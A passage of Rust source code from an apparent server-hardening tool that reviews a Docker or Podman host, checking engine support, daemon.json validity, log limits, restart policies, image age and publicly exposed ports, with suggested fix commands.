                f.push(sys::unchecked("the system's own Docker runs too and was not looked at: run this command as root for it"));
            }
        }
        Engine::Podman => {
            f.push(sys::unchecked(
                "the docker command here is Podman: its log limits and what starts its containers after a reboot are not checked (it has \
                 no daemon and no daemon.json)",
            ));
            if s.system_too {
                f.push(sys::unchecked("root's own Podman containers run too and were not looked at: run this command as root for them"));
            }
        }
    }
    // Docker's packages and builds only: the snap follows by itself, and the distribution repairs its docker.io as long
    // as the release is supported
    if s.engine == Engine::System
        && matches!(s.source, Source::Docker | Source::Copied)
        && let Some((major, minor)) = s.version
        && major < CE_MAINTAINED_SINCE
    {
        let finding = sys::warn(
            "engine-unsupported",
            format!(
                "Docker {}.{} gets no security fixes any more: Docker repairs version {} and newer only",
                major, minor, CE_MAINTAINED_SINCE
            ),
        );
        let effect = s.restart_facts().map(|facts| color::gray(&format!("the upgrade restarts Docker: {}", facts.effect())));
        f.push(if s.source == Source::Docker {
            let how = "a newer docker-ce comes from Docker's package source (download.docker.com), if that supports this release";
            finding.with_details([color::gray(how)].into_iter().chain(effect).collect()).with_fix("sq linux updates upgrade")
        } else {
            let how =
                "it was not installed from a package sq knows: replace it with Docker's own (docs.docker.com/engine/install) or docker.io";
            finding.with_details([color::gray(how)].into_iter().chain(effect).collect())
        });
    }
}

/// daemon.json and the options dockerd is started with: does Docker start again, and are logs limited?
fn review_config(s: &DockerState, f: &mut Vec<Finding>) {
    let path = s.config();
    let when = if s.running { " (it goes on with the old settings until the next restart or reboot)" } else { "" };
    match &s.daemon_json_error {
        // missing rights are not a finding about the server
        Some(e) if e == UNREADABLE => {
            f.push(sys::unchecked(format!("{} needs root to read: log limits and default bind not checked (run without --no-sudo)", path)));
            return;
        }
        Some(e) => {
            f.push(sys::fail("daemon-json-invalid", format!("{} is {}: Docker does not start with it{}", path, e, when)));
            return;
        }
        None => {}
    }
    let both = conflicts(s.daemon_json.as_ref(), &s.dockerd.next);
    for flag in &both {
        let finding = sys::fail(
            format!("config-conflict:{}", flag.key),
            format!("\"{}\" is set in {} and also with {}: Docker does not start with both{}", flag.key, path, flag.describe(), when),
        );
        f.push(if OUR_KEYS.contains(&flag.key.as_str()) {
            finding.with_details(vec![color::gray("the update takes it out of daemon.json")]).with_fix(FIX_UPDATE)
        } else {
            finding.with_details(vec![color::gray("take it out of one of the two places")])
        });
    }
    if let Verdict::Rejected(why) = &s.verdict
        && both.is_empty()
    {
        f.push(sys::fail("daemon-json-rejected", format!("Docker does not start with {}{}: {}", path, when, why)));
    }

    let cfg = s.log_config();
    if s.rotating_driver() && cfg.files().parse::<u32>().is_ok_and(|n| n < cfg.fewest_files()) {
        let finding = sys::fail(
            "log-opts-refused",
            format!(
                "no new container starts{}: the log driver {} packs old files and needs at least 2 (max-file {})",
                if s.pending_restart { " after Docker's next restart" } else { "" },
                cfg.driver,
                cfg.files()
            ),
        );
        f.push(match s.dockerd.sets("log-opts") {
            Some(flag) => finding.with_details(vec![color::gray(&format!("change {}", flag.describe()))]),
            None => finding.with_fix(&format!("{} --max-file {}", FIX_UPDATE, DEFAULT_MAX_FILE)),
        });
        return;
    }
    match cfg.driver.as_str() {
        "json-file" => match &cfg.max_size {
            None if s.containers.as_ref().is_some_and(|list| !list.is_empty() && !list.iter().any(unlimited)) => f.push(sys::info(
                "Docker has no default log limit: the containers here bring their own, a new one without it would log without end (sq linux \
                 docker update)",
            )),
            None => {
                let finding = sys::warn("no-log-limit", "container logs are unlimited: log driver json-file without max-size");
                f.push(match s.dockerd.sets("log-opts") {
                    // daemon.json can't add to options given there
                    Some(flag) => {
                        finding.with_details(vec![color::gray(&format!("add --log-opt max-size=10m where {} is", flag.describe()))])
                    }
                    None => finding.with_fix(FIX_UPDATE),
                });
            }
            Some(size) => f.push(s.in_effect(format!("log-opts max-size={} max-file={}", size, cfg.files()))),
        },
        "local" => {
            f.push(s.in_effect(format!("log driver local (rotates: max-size {}, max-file {})", cfg.size(), cfg.files())));
        }
        "journald" => f.push(s.in_effect("log driver journald: the journal's limits apply (sq linux journal)".to_string())),
        other => f.push(sys::info(format!("log driver {}: logs leave this host or are not kept", other))),
    }
    if s.pending_restart && !s.broken_config() {
        let mut details = vec![color::gray(&format!("dockerd reads the file only when it starts: {}", s.restart_cmd()))];
        if let Some(facts) = s.restart_facts() {
            details.push(color::gray(&format!("a restart: {}", facts.effect())));
        }
        f.push(sys::info(format!("{} was changed after Docker started: its settings are not in effect yet", path)).with_details(details));
    }
}

/// The logs of the containers: without a limit of their own, and how big they are.
fn review_logs(s: &DockerState, list: &[Container], f: &mut Vec<Finding>) {
    let cfg = s.log_config();
    // "json-file without a limit anywhere" is said once for the whole daemon; here: containers that differ from the
    // daemon's default (created before the limit, or with logging options of their own)
    let daemon_unlimited = cfg.driver == "json-file" && cfg.max_size.is_none();
    // not the stopped ones: they write nothing, and the command would run a job again that has done its work
    let old: Vec<&Container> = list.iter().filter(|c| c.running && unlimited(c)).collect();
    if !old.is_empty() && !daemon_unlimited && s.daemon_json_error.is_none() {
        let what = if cfg.driver == "json-file" {
            "created before the limit still log without one"
        } else {
            "log to json-file without a size limit"
        };
        let mut details = Vec::new();
        if cfg.driver != "json-file" {
            details.push(color::gray("set logging options max-size / max-file for them, then create them again:"));
        } else if s.pending_restart {
            details.push(color::gray(&format!(
                "first restart Docker, or the new ones have no limit either: {}. Then create them again:",
                s.restart_cmd()
            )));
        } else {
            details.push(color::gray("create them again:"));
        }
        details.extend(again_for_logs(&old, list));
        f.push(
            sys::warn(
                "containers-without-log-limit",
                format!("{} container(s) {}: {}", old.len(), what, old.iter().map(|c| c.name.as_str()).collect::<Vec<_>>().join(", ")),
            )
            .with_details(details),
        );
    }
    let unknown: Vec<&str> = list.iter().filter(|c| !c.path.is_empty() && c.bytes.is_none()).map(|c| c.name.as_str()).collect();
    if !unknown.is_empty() && !s.root_reads {
        f.push(sys::unchecked("container log sizes need root (sudo without a password prompt, or run as root)"));
    } else if !unknown.is_empty() {
        f.push(sys::info(format!("log size unknown (file missing?): {}", unknown.join(", "))));
    }
    let total: u64 = list.iter().filter_map(|c| c.bytes).sum();
    if let Some(big) = list.iter().filter(|c| c.bytes.is_some()).max_by_key(|c| c.bytes) {
        let msg =
            format!("container logs use {} (largest: {} {})", sys::format_size(total), big.name, sys::format_size(big.bytes.unwrap_or(0)));
        // what `clean` would empty: a running container with a limit stays within it, and small logs are left alone
        let limit = sys::parse_size(DEFAULT_TRUNCATE).unwrap_or(0);
        let loose: u64 = clean_targets(list, limit).0.iter().filter_map(|c| c.bytes).sum();
        f.push(if loose > 1024 * 1024 * 1024 { sys::warn("container-logs-big", msg).with_fix(FIX_CLEAN) } else { sys::info(msg) });
    }
}

/// What is not there any more after a reboot or a restart of Docker.
fn review_restart(s: &DockerState, running: &[&Container], f: &mut Vec<Finding>) {
    let (mut young, mut elsewhere, mut on_failure) = (Vec::new(), Vec::new(), Vec::new());
    for c in running.iter().filter(|c| !c.managed()) {
        match c.restart.as_str() {
            "always" | "unless-stopped" => continue,
            "on-failure" => {
                on_failure.push(c.name.as_str());
                continue;
            }
            _ => {}
        }
        // a database that takes its data along when it goes: said there, with the data (`review_data`)
        if c.auto_remove && data_at_risk(c).is_some() {
            continue;
        }
        let starter = if c.auto_remove && c.name.starts_with("sq-tunnel-") {
            // a session, like the SSH tunnels next to it
            Some("sq tunnel")
        } else {
            s.started_by.iter().find(|(name, _)| *name == c.name).map(|(_, file)| file.as_str())
        };
        if let Some(starter) = starter {
            elsewhere.push(format!("{} ({})", c.name, starter));
        } else if !c.auto_remove {
            let mut details = Vec::new();
            if let Some((file, service)) = &c.compose {
                details.push(color::gray(&format!(
                    "also add  restart: unless-stopped  to service {} in {}: the next docker compose up -d goes by the file",
                    service,
                    compose_file(file)
                )));
            }
            f.push(
                sys::warn(
                    format!("no-restart-policy:{}", c.name),
                    format!("container {} has no restart policy: it stays stopped after a reboot or a Docker restart", c.name),
                )
                .with_details(details)
                .with_fix(&s.engine.cli(&format!("update --restart unless-stopped {}", c.name))),
            );
        } else if s.now > 0 && c.started.is_some_and(|t| s.now - t < DAY) {
            // --rm is for short jobs: one that runs for hours can still be one
            young.push(c.name.as_str());
        } else {
            let mut details = vec![
                color::gray(
                    "Docker can't give it a restart policy (docker update refuses it for --rm), and no systemd unit or cron job here names it",
                ),
                color::gray(&format!(
                    "to keep it: create it again without --rm and with --restart unless-stopped, or let a systemd unit start it ({})",
                    STAYS_NAMED
                )),
            ];
            if !c.unnamed_volumes().is_empty() {
                details.extend(data_notes(&[c], false));
            }
            f.push(
                sys::warn(
                    format!("gone-after-reboot:{}", c.name),
                    format!(
                        "container {} was started with --rm: Docker deletes it when it stops, so after a reboot or a Docker restart it is gone",
                        c.name
                    ),
                )
                .with_details(details),
            );
        }
    }
    if !on_failure.is_empty() {
        f.push(sys::info(format!(
            "restart policy on-failure: {}: after a reboot or a Docker restart, only back if stopped with an error",
            on_failure.join(", ")
        )));
    }
    review_stopped(s, running, f);
    if !young.is_empty() {
        f.push(sys::info(format!("started with --rm less than a day ago, gone after a reboot: {}", young.join(", "))));
    }
    if !elsewhere.is_empty() {
        f.push(sys::info(format!("no restart policy, started by something else: {}", elsewhere.join(", "))));
    }
}

/// Stopped containers that start together with Docker, at the latest at the next reboot. When another one works on the data
/// of a stopped database by now, two servers then write to the same files.
fn review_stopped(s: &DockerState, running: &[&Container], f: &mut Vec<Finding>) {
    let mut others: Vec<&str> = Vec::new();
    for c in s.containers.iter().flatten().filter(|c| starts_with_docker(c)) {
        let data = database_dirs(c).and_then(|dirs| holder(c, &dirs)).filter(|m| !m.source.is_empty());
        let shares =
            |r: &&&Container| data.is_some_and(|m| r.mounts.iter().any(|x| x.rw && x.source == m.source)) && database_dirs(r).is_some();
        let Some(successor) = running.iter().find(shares) else {
            others.push(&c.name);
            continue;
        };
        let no_policy = s.engine.cli(&format!("update --restart no {}", c.name));
        f.push(
            sys::warn(
                format!("two-on-one-data:{}", c.name),
                format!(
                    "container {} is stopped, but its restart policy ({}) starts it at the next reboot or restart of Docker, next to {}, \
                     which works on the same data: two database servers in one folder destroy it",
                    c.name, c.restart, successor.name
                ),
            )
            .with_details(vec![color::gray("once you don't need it any more: docker rm (its data stays, as long as -v is not given)")])
            .with_fix(&no_policy),
        );
    }
    if !others.is_empty() {
        f.push(sys::info(format!(
            "stopped now, but started by the restart policy at the next reboot or restart of Docker: {} (to keep one down: docker update \
             --restart no <name>)",
            short_list(&others, 8)
        )));
    }
}

/// The running containers that use the network of one of these (`network_mode: service:vpn`): it goes away together
/// with the container.
fn in_the_network_of<'a>(list: &[&Container], all: &'a [Container]) -> Vec<&'a Container> {
    let theirs = |u: &Container| list.iter().any(|c| !c.id.is_empty() && u.network == format!("container:{}", c.id));
    all.iter().filter(|u| u.running && theirs(u) && !list.iter().any(|c| c.id == u.id)).collect()
}

/// What to run for the compose projects of these containers, a line for each project, and what to do about others that
/// use the network of one of them. The commands name the services: without that they take the rest of the project along
/// (a database whose newer image waits), and leave out what has a profile.
fn compose_again(list: &[&Container], all: &[Container], steps: &[&str]) -> Vec<String> {
    let mut projects: BTreeMap<String, Vec<&Container>> = BTreeMap::new();
    for c in list.iter().filter(|c| c.compose.is_some()) {
        projects.entry(c.compose_in(&[""])).or_default().push(c);
    }
    let services = |list: &[&Container]| -> Vec<String> {
        let mut names: Vec<String> = list.iter().filter_map(|c| c.compose.as_ref()).map(|(_, name)| util::shell_word(name)).collect();
        names.sort();
        names.dedup();
        names
    };
    let mut out = Vec::new();
    let mut left = in_the_network_of(list, all);
    for (project, mine) in &projects {
        let (same, others): (Vec<_>, Vec<_>) = left.into_iter().partition(|u| u.compose.is_some() && u.compose_in(&[""]) == *project);
        left = others;
        let (names, users) = (services(mine), services(&same));
        let with_names = |step: &&str| -> String {
            let more = users.iter().filter(|u| step.starts_with("up") && !names.contains(u));
            std::iter::once(step.to_string()).chain(names.iter().chain(more).cloned()).collect::<Vec<_>>().join(" ")
        };
        let steps: Vec<String> = steps.iter().map(with_names).collect();
        out.push(format!("{} ({})", mine[0].compose_in(&steps.iter().map(String::as_str).collect::<Vec<_>>()), STAYS));
    }
    if !left.is_empty() {
        out.push(format!(
            "create again after that, because they use the network of one that goes: {}",
            left.iter().map(|u| u.name.as_str()).collect::<Vec<_>>().join(", ")
        ));
    }
    out
}

/// What newer images that wait here mean for these containers, and for the ones that are created again together with them.
fn waiting_along(list: &[&Container], all: &[Container]) -> Vec<String> {
    waiting_versions(&list.iter().copied().chain(in_the_network_of(list, all)).collect::<Vec<_>>())
}

/// Detail lines: how to create this container again, and nothing else. `docker compose up -d` without a name takes the
/// rest of the project along: a database whose next major version waits under its tag, a job that has done its work. For
/// `docker run` only what to know before.
pub fn create_again(c: &Container, all: &[Container]) -> Vec<String> {
    let mut out = waiting_along(&[c], all);
    for (i, line) in compose_again(&[c], all, &["up -d --no-deps"]).iter().enumerate() {
        out.push(color::gray(&if i == 0 && c.compose.is_some() { format!("then {}", line) } else { line.clone() }));
    }
    out
}

/// Every container of the compose projects these belong to: `docker compose down`, then `up -d`, creates all of them again.
fn whole_projects<'a>(list: &[&Container], all: &'a [Container]) -> Vec<&'a Container> {
    let same = |a: &Container, b: &Container| {
        if a.project.is_empty() { a.compose_in(&[""]) == b.compose_in(&[""]) } else { a.project == b.project }
    };
    all.iter().filter(|c| c.compose.is_some() && list.iter().any(|x| x.compose.is_some() && same(x, c))).collect()
}

/// What to know before the network of these projects is created again.
fn before_down_and_up(list: &[&Container], all: &[Container]) -> Vec<String> {
    let theirs = whole_projects(list, all);
    waiting_versions(&theirs).into_iter().chain(data_notes(&theirs, true)).collect()
}

/// How to create these containers again, so that they get the log settings of now, and what that does to their data.
fn again_for_logs(old: &[&Container], all: &[Container]) -> Vec<String> {
    const MOST: usize = 8;
    let mut out = waiting_along(old, all);
    let projects = compose_again(old, all, &["up -d --force-recreate --no-deps"]);
    out.extend(projects.iter().take(MOST).map(|l| color::gray(l)));
    if projects.len() > MOST {
        out.push(color::gray(&format!("… and {} more compose projects", projects.len() - MOST)));
    }
    if old.iter().any(|c| c.compose.is_none() && c.service.is_empty() && !c.pod) {
        out.push(color::gray(&format!("a new docker run ({})", STAYS_NAMED)));
    }
    if old.iter().any(|c| !c.service.is_empty()) {
        out.push(color::gray("a Swarm service: docker service update --force <service>"));
    }
    out.extend(data_notes(old, false));
    out
}

/// How old is the software the running containers use? `now` is the Unix time of this run (0: no ages).
pub fn review_images(list: &[Container], now: i64) -> Vec<Finding> {
    let mut f = Vec::new();
    let running: Vec<&Container> = list.iter().filter(|c| c.running).collect();
    if running.is_empty() || now <= 0 {
        return f;
    }
    // where a newer image is at hand, that is the one thing to say: how old the one in use is comes with it
    let (outdated, current): (Vec<&Container>, Vec<&Container>) = running.iter().partition(|c| c.image_newer.is_some());
    // per image, not per container: the image is what gets updated, however many containers run it
    struct Used<'a> {
        image: &'a str,
        /// The oldest build of this name that runs.
        built: i64,
        days: i64,
        by: Vec<&'a Container>,
    }
    let mut used: Vec<Used> = Vec::new();
    for c in &current {
        let Some(built) = c.image_built else {
            continue;
        };
        let days = (now - built).max(0) / DAY;
        match used.iter_mut().find(|u| u.image == c.image) {
            Some(u) => {
                u.by.push(c);
                (u.built, u.days) = (u.built.min(built), u.days.max(days));
            }
            None => used.push(Used { image: &c.image, built, days, by: vec![c] }),
        }
    }
    used.sort_by_key(|u| std::cmp::Reverse(u.days));
    let names = |by: &[&Container]| by.iter().map(|c| c.name.as_str()).collect::<Vec<_>>().join(", ");
    let built_here = |by: &[&Container]| by.iter().any(|c| c.built_here());
    // `waiting`: the newer image is here already
    let how = |by: &[&Container], waiting: bool| -> Vec<String> {
        let (steps, first): (&[&str], &str) = match (waiting, built_here(by)) {
            (true, _) => (&["up -d --no-deps"], ""),
            (_, true) => (&["build --pull", "up -d --no-deps"], "build the image again (docker build --pull), then "),
            _ => (&["pull", "up -d --no-deps"], "pull the image, then "),
        };
        let mut out = version_notes(by);
        out.extend(waiting_versions(&in_the_network_of(by, list)));
        out.extend(compose_again(by, list, steps).iter().map(|l| color::gray(l)));
        if by.iter().any(|c| c.compose.is_none() && c.service.is_empty()) {
            out.push(color::gray(&format!("docker run: {}create the container again ({})", first, STAYS_NAMED)));
        }
        if by.iter().any(|c| !c.service.is_empty()) {
            out.push(color::gray("Swarm: docker service update --image <image> <service>"));
        }
        out.extend(data_notes(by, false));
        out
    };
    let mut first = true;
    for u in used.iter().filter(|u| u.days >= IMAGE_OLD_DAYS) {
        let public: Vec<&PortBinding> = u.by.iter().flat_map(|c| c.exposed()).collect();
        let published = if public.is_empty() { String::new() } else { format!(" · published port {}", port_list(&public)) };
        let mut details = vec![format!("built {} · used by {}{}", sys::format_date(u.built.div_euclid(DAY)), names(&u.by), published)];
        details.extend(how(&u.by, false));
        if !built_here(&u.by) && std::mem::take(&mut first) {
            details.push(color::gray(
                "a tag with a full version (name:1.2.3) never changes: move to a newer tag. No newer build at all can mean the image \
                 is no longer maintained",
            ));
        }
        f.push(
            sys::warn(
                format!("old-image:{}", u.image),
                format!("image {} was built {} ago: the software inside has had no fixes since", u.image, age_label(u.days)),
            )
            .with_details(details),
        );
    }
    if f.is_empty()
        && outdated.is_empty()
        && let Some(oldest) = used.first()
    {
        f.push(sys::ok(format!(
            "the images of the {} running container(s) are less than 6 months old (oldest: {}, {})",
            used.iter().map(|u| u.by.len()).sum::<usize>(),
            oldest.image,
            age_label(oldest.days)
        )));
    }
    let undated: Vec<&str> = running.iter().filter(|c| c.image_built.is_none() && !c.image.is_empty()).map(|c| c.name.as_str()).collect();
    if !undated.is_empty() {
        f.push(sys::info(format!("image age not known (built without a date, or the image is gone): {}", undated.join(", "))));
    }
    // pulled or built again, but the container was only restarted: it keeps the image it was created with
    let mut waiting: Vec<(&str, Vec<&Container>)> = Vec::new();
    for c in outdated {
        match waiting.iter_mut().find(|(image, _)| *image == c.image) {
            Some((_, by)) => by.push(c),
            None => waiting.push((&c.image, vec![c])),
        }
    }
    for (image, by) in waiting {
        let date = |t: Option<i64>| t.map(|t| sys::format_date(t.div_euclid(DAY))).unwrap_or_default();
        let (old, new) = (date(by.iter().filter_map(|c| c.image_built).min()), date(by.iter().filter_map(|c| c.image_newer).max()));
        let mut details = vec![
            format!("in use: built {} · waiting: built {}", old, new),
            color::gray("a container keeps the image it was created with, also after a restart"),
        ];
        details.extend(how(&by, true));
        f.push(
            sys::warn(
                format!("newer-image:{}", image),
                format!("a newer {} is already on this server, but the old one still runs in: {}", image, names(&by)),
            )
            .with_details(details),
        );
    }
    f
}

/// `5432`, `53/udp`, joined by spaces.
fn port_list(ports: &[&PortBinding]) -> String {
    ports
        .iter()
        .map(|p| if p.proto == "tcp" { p.host_port.to_string() } else { format!("{}/{}", p.host_port, p.proto) })
        .collect::<Vec<_>>()
        .join(" ")
}

/// A compose line with the `# sq-firewall-exception` marker; a comment already there becomes its reason:
/// `- "5245:80"   # admin` → `- "5245:80"  # sq-firewall-exception: admin`.
fn marked(line: &str) -> String {
    match split_comment(line) {
        (code, comment) if !comment.trim().is_empty() => format!("{}  # {}: {}", code.trim_end(), EXCEPTION, comment.trim()),
        (code, _) => format!("{} # {}", code.trim_end(), EXCEPTION),
    }
}

/// Consecutive ports that are one thing to change: a range in one compose entry (`10000-10100:10000-10100/udp`), or in
/// one `-p` of a docker run (there from 4 ports on, because a few neighbours are often written one by one, and only when
/// the ports in the container follow each other as well).
pub fn port_groups(mut ports: Vec<ExposedPort>) -> Vec<Vec<ExposedPort>> {
    ports.sort_by(|a, b| (&a.binding.proto, a.binding.host_port).cmp(&(&b.binding.proto, b.binding.host_port)));
    let place = |e: &ExposedPort| e.entry.as_ref().map(|x| (x.file.clone(), x.line, x.spec.clone()));
    let mut out: Vec<Vec<ExposedPort>> = Vec::new();
    for e in ports {
        let next = out.last().and_then(|g| g.last()).is_some_and(|last| {
            last.binding.proto == e.binding.proto
                && last.binding.host_port.checked_add(1) == Some(e.binding.host_port)
                && (e.entry.is_some() || last.binding.container_port.checked_add(1) == Some(e.binding.container_port))
                && last.service.is_none()
                && e.service.is_none()
                && place(last) == place(&e)
        });
        match out.last_mut() {
            Some(group) if next => group.push(e),
            _ => out.push(vec![e]),
        }
    }
    let mut out: Vec<Vec<ExposedPort>> = out
        .into_iter()
        .flat_map(|g| if g[0].entry.is_none() && g.len() < 4 { g.into_iter().map(|e| vec![e]).collect() } else { vec![g] })
        .collect();
    out.sort_by_key(|g| g[0].binding.host_port);
    out
}

/// `5244/tcp`, `10000-10100/udp`: a group of ports, also in the key of its finding.
fn group_label(ports: &[ExposedPort]) -> String {
    let (first, last) = (&ports[0].binding, &ports[ports.len() - 1].binding);
    if ports.len() == 1 {
        format!("{}/{}", first.host_port, first.proto)
    } else {
        format!("{}-{}/{}", first.host_port, last.host_port, first.proto)
    }
}

/// What a `-p` option gets after its address: `9000:9000`, `10000-10100:10000-10100/udp`.
fn run_spec(ports: &[ExposedPort]) -> String {
    let range = |port: &dyn Fn(&PortBinding) -> u16| {
        let (a, b) = (port(&ports[0].binding), port(&ports[ports.len() - 1].binding));
        if a == b { a.to_string() } else { format!("{}-{}", a, b) }
    };
    let proto = &ports[0].binding.proto;
    let tail = if proto == "tcp" { String::new() } else { format!("/{}", proto) };
    format!("{}:{}{}", range(&|b| b.host_port), range(&|b| b.container_port), tail)
}

/// The finding for one public port (or range) that isn't meant to be public: where it is set, how to keep it on this
/// host, and how to mark it public on purpose (which silences the warning). `all`: every container. `with_data`: also what
/// creating the container again does to its data (once per container).
fn port_finding(c: &Container, ports: &[ExposedPort], all: &[Container], filtered: bool, offer_bind: bool, with_data: bool) -> Finding {
    let (e, b) = (&ports[0], &ports[0].binding);
    let label = group_label(ports);
    let service = e.service.map(|svc| format!(" ({})", svc)).unwrap_or_default();
    let engine = if c.podman { "Podman" } else { "Docker" };
    let unfiltered = format!("({}'s ports aren't filtered by ufw)", engine);
    // the address, unless it is every one
    let on = if matches!(bare_ip(&b.host_ip), "0.0.0.0" | "::" | "" | "*") { String::new() } else { format!(" on {}", b.host_ip) };
    let mut certain = true;
    let msg = match (reach(&b.host_ip), c.network_at(&b.host_ip)) {
        (Reach::Address, Network::Cloud(cloud)) => {
            certain = false;
            format!(
                "{} publishes {}{}{}: open to the local network, and to the internet if {} maps a public address to this server {}",
                c.who(),
                label,
                service,
                on,
                cloud,
                unfiltered
            )
        }
        _ => format!("{} publishes {}{}{} to everyone {}", c.who(), label, service, on, unfiltered),
    };
    let g = |t: &str| color::gray(t);
    const LOCAL: &str = "keep it on this server →";
    const PUBLIC: &str = "public on purpose? silence this warning →";
    let up = create_again(c, all);
    let mut details = Vec::new();
    match (&e.entry, &c.compose) {
        _ if !c.service.is_empty() => {
            let name = if c.service == UNKNOWN_SERVICE { "<service>".to_string() } else { util::shell_word(&c.service) };
            if c.service == UNKNOWN_SERVICE {
                details.push(g("this node is a worker: docker service ls on a manager shows whose port it is"));
            }
            details.push(g(
                "Swarm can't bind a port to one address: take it away (a proxy in the same network still reaches the service), or let the \
                            cloud firewall filter it",
            ));
            let target = if b.container_port == 0 { "<port in the container>".to_string() } else { b.container_port.to_string() };
            // a number alone means TCP on the routing mesh: for anything else it does nothing, or takes the wrong port away
            let target = match (b.proto.as_str(), c.ingress) {
                ("tcp", true) => target,
                (proto, mesh) => format!("target={},protocol={},mode={}", target, proto, if mesh { "ingress" } else { "host" }),
            };
            details.push(format!("{} docker service update --publish-rm {} {}", g("take it away →"), target, name));
            // a task shows the labels of its container, the routing mesh those of the service
            let add = if c.ingress { "--label-add" } else { "--container-label-add" };
            details.push(format!("{} docker service update {} {}={} {}", g(PUBLIC), add, EXCEPTION, label_ports(ports), name));
        }
        (Some(entry), _) => {
            details.push(format!("{} {}", g(&format!("{} line {}:", entry.file, entry.line)), entry.text));
            if !entry.address.is_empty() && reach(&entry.address) == Reach::Local {
                details.push(g("the file already keeps it on this server, but the container was created before that"));
                details.extend(up);
            } else {
                if entry.address == "?" {
                    details.push(g("its address comes from a variable: the value in .env counts, or the one of the shell that started it"));
                }
                details.push(match (entry.long, entry.flow) {
                    (true, _) => format!("{} {}", g(LOCAL), host_ip(entry, LOCAL_BIND)),
                    (false, true) => format!("{} \"{}\" in this list", g(LOCAL), local_spec(&entry.spec)),
                    (false, false) => format!("{} - \"{}\"", g(LOCAL), local_spec(&entry.spec)),
                });
                details.extend(up);
                let whole = if entry.flow { g("  (covers the whole list)") } else { String::new() };
                details.push(format!("{} {}{}", g(PUBLIC), marked(&entry.text), whole));
            }
        }
        (None, Some((file, svc))) if !file.is_empty() => {
            details.push(g(&format!("{} (service {}): no ports entry found for {}", file, svc, b.host_port)));
            details.push(format!("{} \"127.0.0.1:{}\"", g(LOCAL), run_spec(ports)));
            details.extend(up);
            details.push(format!("{} end its ports line with # {}", g(PUBLIC), EXCEPTION));
        }
        _ => {
            details.push(g(&format!("started with docker run (no compose file): {}", label)));
            details.extend(up);
            details.push(format!("{} recreate it with -p 127.0.0.1:{} {}", g(LOCAL), run_spec(ports), g(&format!("({})", STAYS_NAMED))));
            details.push(format!("{} recreate it with --label {}={}", g(PUBLIC), EXCEPTION, label_ports(ports)));
        }
    }
    if with_data {
        details.extend(data_notes(&[c], false));
    }
    let key = format!("public-port:{}:{}", c.key_name(), label);
    let finding = if e.service.is_some() && !filtered && certain { sys::fail(key, msg) } else { sys::warn(key, msg) };
    let finding = finding.owned_by("docker").with_details(details);
    if offer_bind && certain && ports.iter().any(|e| c.default_bound.contains(&e.binding.host_port)) {
        finding.with_fix(FIX_BIND)
    } else {
        finding
    }
}

/// What to do with the `host_ip` key of a long entry: a second one would make the file invalid.
fn host_ip(entry: &ComposePort, address: &str) -> String {
    if entry.address.is_empty() {
        format!("add  host_ip: {}  to this entry", address)
    } else {
        format!("change its host_ip to  {}", address)
    }
}

/// The value of the `sq-firewall-exception` label for these ports: `9000`, `10000-10100`.
fn label_ports(ports: &[ExposedPort]) -> String {
    group_label(ports).split('/').next().unwrap_or_default().to_string()
}

/// Where and how to give one published port an address of its own, so that it stays public whatever the default bind
/// is: its compose line rewritten, or the `docker run` option. A port that is public over IPv6 too needs both.
fn pin_advice(c: &Container, e: &ExposedPort) -> String {
    let quoted = |specs: Vec<String>, each: &str| specs.iter().map(|s| format!("{}\"{}\"", each, s)).collect::<Vec<_>>().join(" and ");
    let spec = run_spec(std::slice::from_ref(e));
    match (&e.entry, &c.compose) {
        (Some(entry), _) if entry.long => {
            let second = if e.v6 { ", and a copy of it with  host_ip: \"::\"" } else { "" };
            format!("{} line {}: {}{}", entry.file, entry.line, host_ip(entry, ALL_BIND), second)
        }
        (Some(entry), _) if entry.flow => {
            format!("{} line {}: {} in this list", entry.file, entry.line, quoted(public_specs(&entry.spec, e.v6), ""))
        }
        (Some(entry), _) => {
            let comment = split_comment(&entry.text).1.trim();
            let tail = if comment.is_empty() { String::new() } else { format!(" # {}", comment) };
            let lines: Vec<String> = public_specs(&entry.spec, e.v6).iter().map(|s| format!("- \"{}\"{}", s, tail)).collect();
            format!("{} line {}: {}", entry.file, entry.line, lines.join("  and  "))
        }
        (None, Some((file, svc))) if !file.is_empty() => format!("{} (service {}): {}", file, svc, quoted(public_specs(&spec, e.v6), "")),
        _ => {
            // the brackets are a pattern to some shells
            let options: Vec<String> = public_specs(&spec, e.v6)
                .iter()
                .map(|s| if s.starts_with('[') { format!("-p '{}'", s) } else { format!("-p {}", s) })
                .collect();
            format!("recreate it with {}", options.join(" "))
        }
    }
}

/// With a default bind of 127.0.0.1, a port that has to be public needs an address of its own: findings for the ones
/// written without it. Public now (bound before the default changed) but private the next time the container or its
/// network is created; or marked public on purpose and private already.
fn pin_findings(all: &[Container], bind: BindDefaults) -> Vec<Finding> {
    let mut f = Vec::new();
    let g = |t: &str| color::gray(t);
    for c in all.iter().filter(|c| c.running && !c.host_network && c.service.is_empty()) {
        let (follows, when) = if c.default_bridge() {
            (bind.bridge, "at its next start")
        } else {
            (bind.networks, "the next time its network is created (docker compose down, then up)")
        };
        if !follows {
            continue;
        }
        let ports = |list: &[ExposedPort]| port_list(&list.iter().map(|e| &e.binding).collect::<Vec<_>>());
        let advice = |list: &[ExposedPort], label: &str| -> Vec<String> {
            let mut out: Vec<String> = list.iter().map(|e| format!("{} {}", g(label), pin_advice(c, e))).collect();
            out.extend(create_again(c, all));
            if c.compose.is_none() {
                out.push(g(STAYS_NAMED));
            }
            out.extend(data_notes(&[c], false));
            out
        };
        let unpinned = c.unpinned_public();
        if !unpinned.is_empty() {
            f.push(
                sys::warn(
                    format!("unpinned-port:{}", c.name),
                    format!(
                        "container {} publishes {} without an address: public now, but {} it binds to {} (the default bind) and nobody \
                         outside reaches it",
                        c.name,
                        ports(&unpinned),
                        when,
                        LOCAL_BIND
                    ),
                )
                .owned_by("docker")
                .with_details(advice(&unpinned, "keep it public →")),
            );
        }
        let hidden = c.hidden_exceptions();
        if !hidden.is_empty() {
            f.push(
                sys::warn(
                    format!("hidden-port:{}", c.name),
                    format!(
                        "container {} has {} marked public on purpose ({}), but it is bound to {} by the default bind: nobody outside \
                         reaches it",
                        c.name,
                        ports(&hidden),
                        EXCEPTION,
                        LOCAL_BIND
                    ),
                )
                .owned_by("docker")
                .with_details(advice(&hidden, "publish it →")),
            );
        }
    }
    f
}

/// Findings for the ports running containers publish to everyone, shared by `sq linux docker review` and
/// `sq linux firewall review`: one warning per port (with the compose line to change, or how to mark it public on
/// purpose), and notes for web ports, ports public on purpose and ports on a private address. `bind`: what daemon.json
/// sets as default address.
pub fn exposure_findings(containers: &[Container], docker_user_rules: Option<usize>, bind: BindDefaults) -> Vec<Finding> {
    let filtered = docker_user_rules.filter(|n| *n > 0);
